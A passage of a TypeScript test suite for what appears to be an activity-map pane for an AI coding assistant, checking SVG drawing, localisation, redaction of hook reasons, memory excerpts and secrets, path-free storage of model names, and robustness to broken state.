test('a long name shrinks inside the core and cannot break the drawing', () => {
  const svg = (name: string) => drawMap({ entries: [], counts: {} }, 1000, setupFrom({ coreName: name }))
  expect(svg('A<B&"C"DEFGHIJK')).toContain('A&lt;B&amp;&quot;C&quot;DEF<')
  expect(svg('ABC')).toContain('font-size="17" letter-spacing="2.5"')
  expect(svg('CLAUDE')).toContain('font-size="13.8"')
  expect(svg('')).toContain('>CLAUDE<')
})

test('the drawing stays within what Svg accepts at its fullest', () => {
  const now = 1_000_000
  const stations = ['you', 'model', 'memory', 'files', 'shell', 'web', 'browser', 'agents', 'skills', 'hooks'] as const
  const board: Board = {
    model: 'claude-opus-5-5',
    step: 12,
    counts: { files: 12345 },
    entries: Array.from({ length: 80 }, (_, i) => ({
      id: String(i),
      station: stations[i % stations.length] as (typeof stations)[number],
      label: 'x'.repeat(70),
      from: 'core' as const,
      startedAt: now - 100 - i,
      status: 'run' as const,
    })),
  }
  const svg = drawMap(board, now, SETUP)
  expect(svg.length).toBeLessThan(131072)
  expect(svg).toContain('<animateMotion')
  expect(svg).toContain('opus 5.5')
  expect(svg).not.toContain('xxxxx')
  expect(svg).not.toContain('NaN')
  // Attributes are well formed: none empty, none run into the next.
  expect(svg).not.toContain('=""')
  expect(/"[a-z-]+="/.test(svg)).toBe(false)
  expect(svg).toContain('font-family="SF Mono, ui-monospace, Menlo, monospace"')
  expect(svg).not.toContain('Infinity')
})

test('with no options set the map speaks English and shows no record numbers', async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('tool.call', () => ({ result: {} }))
  on('classic.UserPromptSubmit', () => ({ additionalContext: ['• [#12 excerpt] text of a note'] }))

  await $.classic.UserPromptSubmit({ prompt: 'hi', permission_mode: 'default' } as never)
  await $.tool.call({ tool: 'Read', file_path: '/a/b/content.py' })
  await $.tool.call({ tool: 'Bash', command: 'recall add note', description: 'Save a note' })

  for (const surface of ['terminal', 'desktop'] as const) {
    const ui = await $.ui.mount({ ...PANE, surface })
    expect(await ui.find({ type: 'Text', text: /[а-яё]/i })).toBeUndefined()
    expect((await ui.find({ type: 'Text', text: /added context to the message/ }))?.text).toContain('Hooks')
    expect((await ui.find({ type: 'Text', text: /b\/content\.py/ }))?.text).toContain('Files')
    expect((await ui.find({ type: 'Text', text: /Save a note/ }))?.text).toContain('Shell')
    expect(await ui.find({ type: 'Text', text: /#12/ })).toBeUndefined()
    await ui.unmount()
  }
})

// The pane's background as the engine is asked for it, by what `paneBackground` says.
async function openedWith(...[$, on]: Parameters<TestBody>): Promise<unknown[]> {
  const asked: unknown[] = []
  on('clock.now', () => ({ value: 1_000_000 }))
  on('command.register', () => ({ value: { command: 'lot-map' } }))
  on('ui.open', (_, e) => {
    asked.push('backgroundColor' in e ? e.backgroundColor : 'none')
    return { value: { isPlaced: true } }
  })
  on('session.start', (_, e) => ({ cwd: e.cwd }))
  await $.session.start({ cwd: '/', surface: 'terminal', isInteractive: true })
  return asked
}

test('by default the pane is opened without a background of its own', async ($, on) => {
  expect(await openedWith($, on)).toEqual(['none'])
})

test('paneBackground transparent opens the pane transparent', { options: { paneBackground: 'transparent' } }, async ($, on) => {
  expect(await openedWith($, on)).toEqual(['transparent'])
})

test('paneBackground #rrggbb opens the pane in that colour', { options: { paneBackground: '#0A0F1A' } }, async ($, on) => {
  expect(await openedWith($, on)).toEqual(['#0a0f1a'])
})

test('an unknown paneBackground keeps the theme\'s', { options: { paneBackground: 'clear' } }, async ($, on) => {
  expect(await openedWith($, on)).toEqual(['none'])
})

test('a call shows on the pane, on every surface', { options: OWN }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('command.register', () => ({ value: { command: 'lot-map' } }))
  on('ui.open', () => ({ value: { isPlaced: true } }))
  on('session.start', (_, e) => ({ cwd: e.cwd }))
  on('tool.call', () => ({ result: {} }))

  await $.session.start({ cwd: '/', surface: 'desktop', isInteractive: true })
  await $.tool.call({ tool: 'Read', file_path: '/a/b/content.py' })

  for (const surface of ['terminal', 'desktop', 'vscode', 'mobile'] as const) {
    const ui = await $.ui.mount({ ...PANE, surface })
    expect((await ui.find({ type: 'Text', text: /b\/content\.py/ }))?.text).toContain('Файлы')
    await ui.unmount()
  }
})

test('a call a settings hook refused reads as blocked, with the hook lit and its words kept back', { options: OWN }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('classic.PreToolUse', () => ({ deny: 'JUDGE: found key sk-private\nCommand: secret' }))
  on('tool.call', () => ({ result: {} }))
  let kept: Board = { entries: [], counts: {} }
  on('state.set', ((_: unknown, e: { value?: { value?: Board } }, next: (e: unknown) => unknown) => ((kept = e.value?.value ?? kept), next(e))) as never)

  await $.tool.call({ tool: 'Bash', command: 'git status', description: 'Показать статус' })

  expect(kept.entries.filter(e => e.station === 'shell').map(e => e.status)).toEqual(['block'])

  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect((await ui.find({ type: 'Text', text: /остановил Bash/ }))?.text).toContain('Хуки')
  expect((await ui.find({ type: 'Text', text: /Показать статус/ }))?.text).toContain('✕')
  expect(await ui.find({ type: 'Text', text: /JUDGE|sk-private|secret/ })).toBeUndefined()
  await ui.unmount()
})

test('what is remembered between two events is held to a count, the oldest dropped first', () => {
  // A refusal waits for its call, a subagent's name for its steps: either may never come, and neither may stay for good.
  const refused = new Set<string>()
  for (let i = 0; i < 100; i++) {
    refused.add(`call-${i}`)
    keepNewest(refused, 64)
  }
  expect(refused.size).toBe(64)
  expect(refused.has('call-35')).toBe(false)
  expect(refused.has('call-36')).toBe(true)
  expect(refused.has('call-99')).toBe(true)
  const crew = new Map([['a', 'one'], ['b', 'two'], ['c', 'three']])
  keepNewest(crew, 2)
  expect([...crew.keys()]).toEqual(['b', 'c'])
  // Under the count nothing goes.
  keepNewest(crew, 2)
  expect(crew.size).toBe(2)
})

test('with hookReasons on, the first line of a refusal shows and the rest does not', { options: { ...OWN, hookReasons: true } }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('classic.PreToolUse', () => ({ deny: 'JUDGE: нельзя\nCommand: secret' }))
  on('tool.call', () => ({ result: {} }))

  await $.tool.call({ tool: 'Bash', command: 'git status', description: 'Показать статус' })

  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect((await ui.find({ type: 'Text', text: /JUDGE/ }))?.text).toContain('Хуки')
  expect(await ui.find({ type: 'Text', text: /secret/ })).toBeUndefined()
  await ui.unmount()
})

test('an error of the tool itself is no refusal: the hooks station stays dark', { options: OWN }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('tool.call', () => ({ result: {}, isError: true, text: 'Exit code 1\nls: /nowhere: No such file or directory' }))

  await $.tool.call({ tool: 'Bash', command: 'ls /nowhere', description: 'Показать папку' })

  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect(await ui.find({ type: 'Text', text: /остановил Bash/ })).toBeUndefined()
  expect((await ui.find({ type: 'Text', text: /Показать папку/ }))?.text).toContain('✕')
  await ui.unmount()
})

test('memory a hook adds shows as numbers, never as its text', { options: OWN }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('classic.UserPromptSubmit', () => ({ additionalContext: ['• [#1971 excerpt] тайный текст записи\n• [#277 excerpt] ещё'] }))

  await $.classic.UserPromptSubmit({ prompt: 'привет', permission_mode: 'default' } as never)

  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect((await ui.find({ type: 'Text', text: /записей 2/ }))?.text).toContain('#1971 #277')
  expect(await ui.find({ type: 'Text', text: /тайный/ })).toBeUndefined()
  await ui.unmount()
})

test('a broken board never stops the tool', async ($, on) => {
  on('state.get', () => { throw new Error('no state') })
  on('state.set', () => { throw new Error('no state') })
  on('tool.call', () => ({ result: { ok: true } }))

  const ran = await $.tool.call({ tool: 'Read', file_path: '/a' })
  expect(ran.deny).toBeUndefined()
  expect(ran.result).toEqual({ ok: true })
})

test('the model\'s name is kept cleaned, as it is drawn: nothing but plain text is stored between sessions', async ($, on) => {
  const kept = fakeStore(on as never)
  on('clock.now', () => ({ value: 1_000_000 }))
  on('session.start', (_, e) => ({ cwd: e.cwd }))
  on('session.usage', () => ({ value: { startedAt: 0, context: { window: 1_000_000, percent: 1, tokens: 10_000 } } }) as never)
  on('turn.step', async function* (_, e) {
    return { turnId: e.turnId, index: e.index, answer: '', toolUses: [] } as never
  })
  await $.session.start({ cwd: '/w', surface: 'desktop', isInteractive: true })
  for await (const _ of $.turn.step({ turnId: 't1', index: 0, model: `claude\u0007-x\n${'y'.repeat(200)}`, messageCount: 1 } as never)) void _
  const stored = String(modelsOf(kept.get('lastModels')).get(folderKey('/w')))
  expect(JSON.stringify(kept.get('lastModels'))).toContain(JSON.stringify(stored))
  expect(stored.length).toBeLessThanOrEqual(60)
  expect(/[\u0000-\u001f]/.test(stored)).toBe(false)
  expect(stored.startsWith('claude')).toBe(true)
})

test('two rows made at one moment never share an id, whatever the random part gives', () => {
  // The same moment and the same random number, as under a clock and a chance that stand still: the count tells them apart.
  const ids = Array.from({ length: 500 }, (_, count) => idOf(1_000_000, count, 0.5))
  expect(new Set(ids).size).toBe(500)
  // No two different triples read the same: the parts are held apart.
  expect(idOf(36, 1, 0.5)).not.toBe(idOf(1, 37, 0.5))
  // And the ids the mod makes count up by themselves.
  const made = [newId(1_000_000), newId(1_000_000)].map(id => id.split('-')[1])
  expect(made[0]).not.toBe(made[1])
})

test('a folder\'s mark stands for its path: sixteen hex digits, the same for the same path, and no path in it', () => {
  const home = '/Users/someone/work/secret-project'
  expect(folderKey(home)).toMatch(/^[0-9a-f]{16}$/)
  expect(folderKey(home)).toBe(folderKey(home))
  // Paths that differ by one character, by case, by a slash at the end; the empty one; a Windows one; one not in Latin letters.
  const paths = [home, `${home}2`, home.toUpperCase(), `${home}/`, '', '/', 'C:\\Users\\someone\\work', '/Users/кто-то/работа', '/w', '/x']
  expect(new Set(paths.map(folderKey)).size).toBe(paths.length)
  // The two halves are two sums, not one written twice.
  for (const path of paths) expect(folderKey(path).slice(0, 8)).not.toBe(folderKey(path).slice(8))
  // An earlier version's key holds the path or the mark, and stands for the same folder either way.
  expect(markInOldKey(`model:${home}`)).toBe(folderKey(home))
  expect(markInOldKey(`model:${folderKey(home)}`)).toBe(folderKey(home))
  for (const other of ['mapZoom', 'paneMin', 'offSessions', 'lastModels', 'model']) expect(markInOldKey(other)).toBeUndefined()
})

test('no folder\'s path stays in the store: what earlier versions kept, a key a folder, is moved to one list of marks', { options: OWN }, async ($, on) => {
  const kept = fakeStore(on as never)
  const here = '/Users/someone/work/secret-project'
  const there = '/Users/someone/other'
  kept.set(`model:${here}`, 'claude-opus-5-5')
  kept.set(`model:${there}`, `claude\u0007-x\n${'y'.repeat(200)}`)
  kept.set('model:/Users/someone/third', { not: 'a name' })
  // From 0.16.0 on the key held the mark; where a folder has both, the mark's is the newer.
  kept.set(`model:${folderKey('/x')}`, 'claude-haiku-5-5')
  kept.set('model:/both', 'claude-opus-5-5')
  kept.set(`model:${folderKey('/both')}`, 'claude-sonnet-5-6')
  kept.set('mapZoom', 0.75)
  kept.set('paneMin', true)
  kept.set('offSessions', ['s1'])
  on('clock.now', () => ({ value: 1_000_000 }))
  on('session.start', (_, e) => ({ cwd: e.cwd }))
  on('turn.step', async function* () {
    return { turnId: 't1', index: 0, answer: '', toolUses: [] } as never
  })
  await $.session.start({ cwd: here, surface: 'desktop', isInteractive: true })

  expect([...kept.keys()].filter(key => /[/\\]/.test(key))).toEqual([])
  expect([...kept.keys()].some(key => key.includes('someone'))).toBe(false)
  expect([...kept.keys()].filter(key => key.startsWith('model:'))).toEqual([])
  const models = modelsOf(kept.get('lastModels'))
  // In the order they were made, so that the newest are the last to be forgotten.
  expect([...models.keys()]).toEqual([here, there, '/x', '/both'].map(folderKey))
  expect(models.get(folderKey(here))).toBe('claude-opus-5-5')
  expect(models.get(folderKey('/both'))).toBe('claude-sonnet-5-6')
  const other = String(models.get(folderKey(there)))
  expect(other.length).toBeLessThanOrEqual(60)
  expect(/[\u0000-\u001f]/.test(other)).toBe(false)
  // What was no name is dropped with its key, and the rest of the store is as it was.
  expect(models.has(folderKey('/Users/someone/third'))).toBe(false)
  expect(kept.get('mapZoom')).toBe(0.75)
  expect(kept.get('paneMin')).toBe(true)
  expect(kept.get('offSessions')).toEqual(['s1'])

  // The model kept under the path is the one this session starts from: another one is a change, with a row.
  for await (const _ of $.turn.step(stepOn('claude-fable-5-2'))) void _
  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect((await ui.find({ type: 'Text', text: /→/ }))?.text).toContain('opus 5.5 → fable 5.2')
  await ui.unmount()
  // The folder just used is the newest of the list.
  expect([...modelsOf(kept.get('lastModels'))].at(-1)).toEqual([folderKey(here), 'claude-fable-5-2'])
})

test('a store that cannot be listed still gives the last model, from the mark or from the path an earlier version used', { options: OWN }, async ($, on) => {
  const kept = new Map<string, unknown>([['model:/w', 'claude-opus-5-5']])
  on('store.get' as never, ((_: unknown, e: { key: string }) => ({ value: kept.get(e.key) })) as never)
  on('store.set' as never, ((_: unknown, e: { key: string; value: unknown }) => (kept.set(e.key, e.value), { value: undefined })) as never)
  on('store.keys' as never, (() => { throw new Error('no list') }) as never)
  on('clock.now', () => ({ value: 1_000_000 }))
  on('session.start', (_, e) => ({ cwd: e.cwd }))
  on('turn.step', async function* () {
    return { turnId: 't1', index: 0, answer: '', toolUses: [] } as never
  })
  await $.session.start({ cwd: '/w', surface: 'desktop', isInteractive: true })
  for await (const _ of $.turn.step(stepOn('claude-fable-5-2'))) void _
  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect((await ui.find({ type: 'Text', text: /→/ }))?.text).toContain('opus 5.5 → fable 5.2')
  await ui.unmount()
  expect(kept.get('lastModels')).toEqual([[folderKey('/w'), 'claude-fable-5-2']])
})

test('the last models are held to two hundred folders, the one not used for the longest forgotten first', async ($, on) => {
  const kept = fakeStore(on as never)
  let writes = 0
  const put = kept.set.bind(kept)
  Object.defineProperty(kept, 'set', { value: (key: string, value: unknown) => (writes++, put(key, value)) })
  on('clock.now', () => ({ value: 1_000_000 }))
  on('session.start', (_, e) => ({ cwd: e.cwd }))
  on('turn.step', async function* () {
    return { turnId: 't1', index: 0, answer: '', toolUses: [] } as never
  })
  // What 0.16.3 left behind on a machine of many worktrees: a key for each, in the order they were made.
  for (let i = 0; i < 350; i++) kept.set(`model:${folderKey(`/tree/${i}`)}`, 'claude-opus-5-5')
  kept.set('lastModels', [[folderKey('/known'), 'claude-opus-5-5'], 'no pair', [folderKey('/odd')], ['/a/path', 'claude-opus-5-5'], [folderKey('/odd'), 7]])
  const session = async (cwd: string, steps: number): Promise<void> => {
    await $.session.start({ cwd, surface: 'desktop', isInteractive: true })
    for (let i = 0; i < steps; i++) for await (const _ of $.turn.step(stepOn('claude-opus-5-5'))) void _
  }
  await session('/tree/300', 1)
  const marks = (): string[] => [...modelsOf(kept.get('lastModels')).keys()]
  expect([...kept.keys()]).toEqual(['lastModels'])
  expect(marks().length).toBe(FOLDERS_KEPT)
  // The newest of the old ones found room; the folder this version knew kept its place; the one used now is the last.
  expect(marks()[0]).toBe(folderKey('/tree/151'))
  expect(marks().slice(-2)).toEqual([folderKey('/known'), folderKey('/tree/300')])
  // Once kept, a step writes nothing more.
  const before = writes
  for (let i = 0; i < 5; i++) for await (const _ of $.turn.step(stepOn('claude-opus-5-5'))) void _
  expect(writes).toBe(before)
  // A new folder takes the place of the one not used for the longest.
  await keepModel(storeOf(kept), '/new', 'claude-opus-5-5')
  expect(marks().length).toBe(FOLDERS_KEPT)
  expect(marks().includes(folderKey('/tree/151'))).toBe(false)
  expect(marks().at(-1)).toBe(folderKey('/new'))
  expect(await lastModelIn(storeOf(kept), '/tree/300')).toBe('claude-opus-5-5')
  expect(await lastModelIn(storeOf(kept), '/tree/2')).toBeUndefined()
})

test('what an earlier version stored is declined', { options: OWN }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('state.get', () => ({ value: { value: { rows: 1 }, version: 1 } }))

  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect((await ui.find({ type: 'Text', text: /Пока ничего/ }))?.text).toBe('Пока ничего не было.')
  await ui.unmount()
})

const STEP = { turnId: 't1', index: 0, model: 'claude-opus-5-5', messageCount: 1 } as const

test('a model step streams through untouched and shows on the map', { options: OWN }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('turn.step', async function* () {
    yield { kind: 'text', index: 0, text: 'первый' } as never
    yield { kind: 'text', index: 0, text: 'второй' } as never
    return { turnId: 't1', index: 0, answer: '', toolUses: [] } as never
  })

  const seen: unknown[] = []
  const stream = $.turn.step(STEP)
  for await (const chunk of stream) seen.push(chunk)
  expect(seen).toEqual([{ kind: 'text', index: 0, text: 'первый' }, { kind: 'text', index: 0, text: 'второй' }])

  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  const row = await ui.find({ type: 'Text', text: /шаг 1/ })
  expect(row?.text).toContain('Модель')
  expect(row?.text).toContain('opus 5.5')
  await ui.unmount()
})

test('a broken board never stops a model step', async ($, on) => {
  on('state.get', () => { throw new Error('no state') })
  on('state.set', () => { throw new Error('no state') })
  on('clock.now', () => { throw new Error('no clock') })
  on('turn.step', async function* () {
    yield { kind: 'text', index: 0, text: 'дошло' } as never
    return { turnId: 't1', index: 0, answer: '', toolUses: [] } as never
  })

  const seen: unknown[] = []
  for await (const chunk of $.turn.step(STEP)) seen.push(chunk)
  expect(seen).toEqual([{ kind: 'text', index: 0, text: 'дошло' }])
})

// A stream left running makes the kit wait at every call after it: the time allowed here, and in the four like it, is for that.
test('the end of a turn settles a call that never reported back', { options: OWN, timeoutMs: 30_000 }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('turn.complete', () => ({ text: '' }))
  on('turn.step', async function* () {
    yield { kind: 'text', index: 0, text: 'и всё' } as never
    return { turnId: 't1', index: 0, answer: '', toolUses: [] } as never
  })
  // A step that was never read to its end stays "running", as an interrupted call does.
  const hanging = $.turn.step(STEP)[Symbol.asyncIterator]()
  await hanging.next()

  await $.turn.complete({ answer: '', durationMs: 1, isAborted: true, turnId: 't1', reason: 'aborted' } as never)

  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect((await ui.find({ type: 'Text', text: /ход прерван/ }))?.text).toContain('Ты')
  expect(await ui.find({ type: 'Text', text: /идёт/ })).toBeUndefined()
  await ui.unmount()
})

// ---- what the second version added ---------------------------------------------------------------

const entry = (station: Entry['station'], startedAt: number, more: Partial<Entry> = {}): Entry => ({
  id: `${station}${startedAt}`,
  station,
  label: station,
  from: 'core',
  startedAt,
  endedAt: startedAt + 10,
  status: 'ok',
  ...more,
})

test('the route is the main loop\'s stations in order, repeats and model steps left out', () => {
  const entries = [
    entry('you', 1, { from: 'inbound' }),
    entry('model', 2),
    entry('memory', 3),
    entry('memory', 4),
    entry('model', 5),
    entry('files', 6),
    entry('shell', 7, { from: 'agents', agentId: 'a1' }),
    entry('shell', 8),
  ]
  expect(routeOf(entries).map(stop => stop.station)).toEqual(['you', 'memory', 'files', 'shell'])
  expect(routeOf(entries)[1]?.at).toBe(4)
  expect(routeOf(entries, 2).map(stop => stop.station)).toEqual(['files', 'shell'])

  const svg = drawMap({ entries, counts: {} }, 5000, STRANGER)
  expect(svg.split('<path d="M').length - 1).toBe(3)
  expect(svg).toContain('stroke-dashoffset')
})

test('finished calls in a row at one station fold into one row, anything else stands alone', () => {
  const rows = foldRows([
    entry('files', 1),
    entry('files', 20),
    entry('files', 40),
    entry('shell', 60, { status: 'err' }),
    entry('shell', 80, { status: 'err' }),
    entry('model', 100, { mark: 'switch' }),
    entry('files', 120, { status: 'run', endedAt: undefined }),
    entry('files', 140),
  ])
  expect(rows.map(row => `${row.entry.station} ${row.times} ${row.tookMs}`)).toEqual([
    'files 1 10',
    'files 1 0',
    'model 1 10',
    'shell 1 10',
    'shell 1 10',
    'files 3 30',
  ])
  expect(foldRows(Array.from({ length: 40 }, (_, i) => entry(i % 2 ? 'files' : 'shell', i * 20))).length).toBe(16)
})

test('a spoke wears in with use and memory has a colour of its own', () => {
  const quiet = drawMap({ entries: [], counts: {} }, 1000, STRANGER)
  const busy = drawMap({ entries: [], counts: { files: 200, memory: 9 }, pushed: 4 }, 1000, STRANGER)
  expect(quiet).not.toContain('stroke-width="3.6"')
  expect(busy).toContain('stroke-width="3.6"')
  expect(busy).toContain('>5 <tspan fill="#62c7ba">↓4</tspan>')
  expect(drawMap({ entries: [], counts: { memory: 4 }, pushed: 4 }, 1000, STRANGER)).toContain('><tspan fill="#62c7ba">↓4</tspan>')
})

test('a long call shows two clock hands, several at once a count, a fault a dot until the next message', () => {
  const now = 1_000_000
  const running = (startedAt: number): Entry => entry('shell', startedAt, { status: 'run', endedAt: undefined })
  const one = drawMap({ entries: [running(now - 90_000)], counts: { shell: 1 } }, now, STRANGER)
  expect(one).toContain('begin="-30.000s" dur="60.000s" repeatCount="indefinite"')
  expect(one).toContain('begin="-90.000s" dur="600.000s" fill="freeze"')
  expect(one).not.toContain('×')
  const three = drawMap({ entries: [running(now - 300), running(now - 200), running(now - 100)], counts: { shell: 3 } }, now, STRANGER)
  expect(three).toContain('>×3<')
  expect(drawMap({ entries: [], counts: {}, faults: { shell: 2 } }, now, STRANGER)).toContain('font-weight="700" fill="#0a0c11">2<')
  expect(drawMap({ entries: [], counts: {} }, now, STRANGER)).not.toContain('font-weight="700"')
})

test('the context ring, the crew, the model change and the light theme are drawn only when there is something to show', () => {
  const now = 1_000_000
  const bare = drawMap({ entries: [], counts: {} }, now, STRANGER)
  expect(bare).not.toContain('pathLength="100"')
  expect(bare).not.toContain('animateTransform')
  expect(bare).toContain('#0a0c11')

  const full = drawMap({ entries: [], counts: {}, model: 'claude-fable-5-2', context: 92.4, agents: ['a', 'b'], switchedAt: now - 2000 }, now, STRANGER)
  expect(full).toContain('stroke="#e8654f" pathLength="100" stroke-dasharray="92 100"')
  expect(full).toContain('>92%<')
  expect(full.split('<animateTransform').length - 1).toBe(2)
  expect(full).toContain('repeatCount="4" fill="freeze"')
  expect(drawMap({ entries: [], counts: {}, switchedAt: now - 9000 }, now, STRANGER)).not.toContain('repeatCount="1" fill="freeze"')

  // Left to itself the map is drawn dark and carries the rules that repaint it on a light surface; a set theme carries none.
  expect(bare).toContain('<style>@media (prefers-color-scheme: light){[fill="#0a0c11"]{fill:#f5f2ea}')
  expect(bare).toContain('<rect width="460" height="430" rx="12" fill="#0a0c11"/>')
  const dark = drawMap({ entries: [], counts: {} }, now, setupFrom({ theme: 'dark' }))
  expect(dark).not.toContain('<style>')
  expect(dark).not.toContain('#f5f2ea')
  const light = drawMap({ entries: [], counts: {} }, now, setupFrom({ theme: 'light' }))
  expect(light).not.toContain('<style>')
  expect(light).toContain('<rect width="460" height="430" rx="12" fill="#f5f2ea"/>')
  // Whatever is lit, every color the dark drawing uses is one the rules know.
  const lit = drawMap(
    { entries: [entry('memory', now - 100, { from: 'inbound' }), entry('shell', now - 50, { status: 'err' }), entry('files', now - 20, { status: 'run', endedAt: undefined })], counts: { files: 50, memory: 3 }, pushed: 1, faults: { shell: 1 }, context: 80, agents: ['a'], switchedAt: now - 10, model: 'claude-fable-5-2' },
    now,
    setupFrom({ theme: 'dark' }),
  )
  const known = new Set(['#0a0c11', '#12151c', '#272c36', '#1a1e27', '#ebe6dc', '#9ba1ab', '#6b7280', '#e1ac6e', '#f0c595', '#e8654f', '#62c7ba', '#a5e6dc', '#ebe6dd'])
  expect([...new Set(lit.match(/#[0-9a-f]{6}/g) ?? [])].filter(color => !known.has(color))).toEqual([])
})

const stepOn = (model: string) => ({ turnId: 't1', index: 0, model, messageCount: 1 }) as const

test('a model that changes mid-session is a row of its own, and the first model of a session is not', { options: OWN }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('turn.step', async function* () {
    return { turnId: 't1', index: 0, answer: '', toolUses: [] } as never
  })
  for (const model of ['claude-opus-5-5', 'claude-opus-5-5', 'claude-fable-5-2']) {
    for await (const _ of $.turn.step(stepOn(model))) void _
  }

  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  const row = await ui.find({ type: 'Text', text: /→/ })
  expect(row?.text).toContain('◆ Модель')
  expect(row?.text).toContain('opus 5.5 → fable 5.2')
  expect((await ui.find({ type: 'Text', text: /\+1/ }))?.text).toContain('opus 5.5 · шаг 1')
  await ui.unmount()
})

// With a step left hanging on purpose this test takes 4.6 s on the machine PRINCIPLES.md names and 4.7 to 5.0 s on CI,
// against the test kit's 5 s; where the time goes was not traced. It asserts nothing about time.
test('a subagent circles the agents station until its loop ends, and its hanging call is settled then', { options: OWN, timeoutMs: 30_000 }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('turn.complete', () => ({ text: '' }))
  on('turn.step', async function* () {
    yield { kind: 'text', index: 0, text: 'x' } as never
    return { turnId: 't2', index: 0, answer: '', toolUses: [] } as never
  })
  const hanging = $.turn.step({ ...stepOn('claude-haiku-5-5'), turnId: 't2', agentId: 'a1' } as never)[Symbol.asyncIterator]()
  await hanging.next()

  let ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  // The row is running: its mark says so, and its time column holds the word, which the second mount below sees gone.
  expect(await ui.find({ type: 'Text', text: /^● .*субагент/ })).toBeDefined()
  expect((await ui.find({ type: 'Svg' }))?.props.source).toContain('animateTransform')
  await ui.unmount()

  await $.turn.complete({ answer: '', durationMs: 1, isAborted: false, turnId: 't2', reason: 'answer', agentId: 'a1' } as never)

  ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect(await ui.find({ type: 'Text', text: /идёт/ })).toBeUndefined()
  expect(await ui.find({ type: 'Text', text: /ответ готов/ })).toBeUndefined()
  expect((await ui.find({ type: 'Svg' }))?.props.source).not.toContain('animateTransform')
  await ui.unmount()
})

test('what goes wrong stays on its station until the next message; an interrupted turn is no fault', { options: OWN }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('turn.complete', () => ({ text: '' }))
  on('turn.start', (_, e) => ({ turnId: e.turnId }) as never)
  on('tool.call', () => ({ result: {}, isError: true }) as never)

  await $.tool.call({ tool: 'Bash', command: 'git status', description: 'Показать статус' })
  await $.turn.complete({ answer: '', durationMs: 1, isAborted: true, turnId: 't1', reason: 'aborted' } as never)

  const dots = async (): Promise<number> => {
    const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
    const source = String((await ui.find({ type: 'Svg' }))?.props.source)
    await ui.unmount()
    return source.split('font-weight="700"').length - 1
  }
  expect(await dots()).toBe(1)
  await $.turn.start({ text: 'дальше', turnId: 't2' } as never)
  expect(await dots()).toBe(0)
})

test('the context window shows as soon as the engine tells how full it is', { options: OWN }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('session.usage', () => ({ value: { startedAt: 0, context: { window: 200000, percent: 37 } } }) as never)
  on('turn.step', async function* () {
    return { turnId: 't1', index: 0, answer: '', toolUses: [] } as never
  })
  for await (const _ of $.turn.step(stepOn('claude-opus-5-5'))) void _

  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect((await ui.find({ type: 'Svg' }))?.props.source).toContain('>37%<')
  // Beside the drawing the line of now says only what runs: the drawing has the figure and the model already.
  const idle = await ui.find({ type: 'Text', text: /Ожидание/ })
  expect(idle?.text).toBe('Ожидание')
  // In the theme's text colour, not the terminal's default, which a light terminal makes black on a dark pane.
  expect(idle?.props.color).toBe('text')
  await ui.unmount()

  // A terminal has no drawing, so the figure and the model stand at the right of that line, apart from the words.
  const term = await $.ui.mount({ ...PANE, surface: 'terminal' })
  expect((await term.find({ type: 'Text', text: /^37%/ }))?.text).toBe('37% · opus 5.5')
  await term.unmount()
})

test('the ring can be turned so that the person is at the bottom and the network at the top', () => {
  const heightOf = (svg: string, name: string): number => Number(new RegExp(`y="([\\d.]+)"[^>]*>${name}<`).exec(svg)?.[1])
  const board: Board = { entries: [], counts: {} }
  const usual = drawMap(board, 1000, setupFrom({ theme: 'dark' }))
  const turned = drawMap(board, 1000, setupFrom({ theme: 'dark', layout: 'you-bottom' }))
  expect(heightOf(usual, 'You')).toBeLessThan(heightOf(usual, 'Network'))
  expect(heightOf(turned, 'You')).toBe(heightOf(usual, 'Network'))
  expect(heightOf(turned, 'Network')).toBe(heightOf(usual, 'You'))
  expect(heightOf(turned, 'Browser')).toBe(heightOf(usual, 'Model'))
  // A turned map does not leak into the next one drawn, and nonsense counts as not set.
  expect(drawMap(board, 1000, setupFrom({ theme: 'dark' }))).toBe(usual)
  expect(drawMap(board, 1000, setupFrom({ theme: 'dark', layout: 'sideways' }))).toBe(usual)
})

test('the map paints its ground unless told to leave the surface showing', () => {
  const board = { entries: [], counts: {} } as never
  const ground = /<rect width="460" height="430" rx="12"/
  expect(drawMap(board, 0, SETUP)).toMatch(ground)
  expect(drawMap(board, 0, setupFrom({ ...OWN, background: 'clear' }))).toMatch(ground)
  const bare = drawMap(board, 0, setupFrom({ ...OWN, background: 'transparent' }))
  expect(bare).not.toMatch(ground)
  expect(bare).toContain('ДОМ')
  // The setting does not leak into the next drawing.
  expect(drawMap(board, 0, SETUP)).toMatch(ground)
})

test('with no description a shell line is named by its command and by nothing it sets, sends or keeps', () => {
  const SECRET = 'SECRET123'
  const read = (tool: string, command: string) => classify(tool, { command }, STRANGER)
  // PowerShell: what is kept in a variable is a value, and the command is the next one.
  expect(read('PowerShell', `$token = "ghp_${SECRET}"; Invoke-RestMethod https://api.github.com`)).toEqual({ station: 'web', label: 'Invoke-RestMethod' })
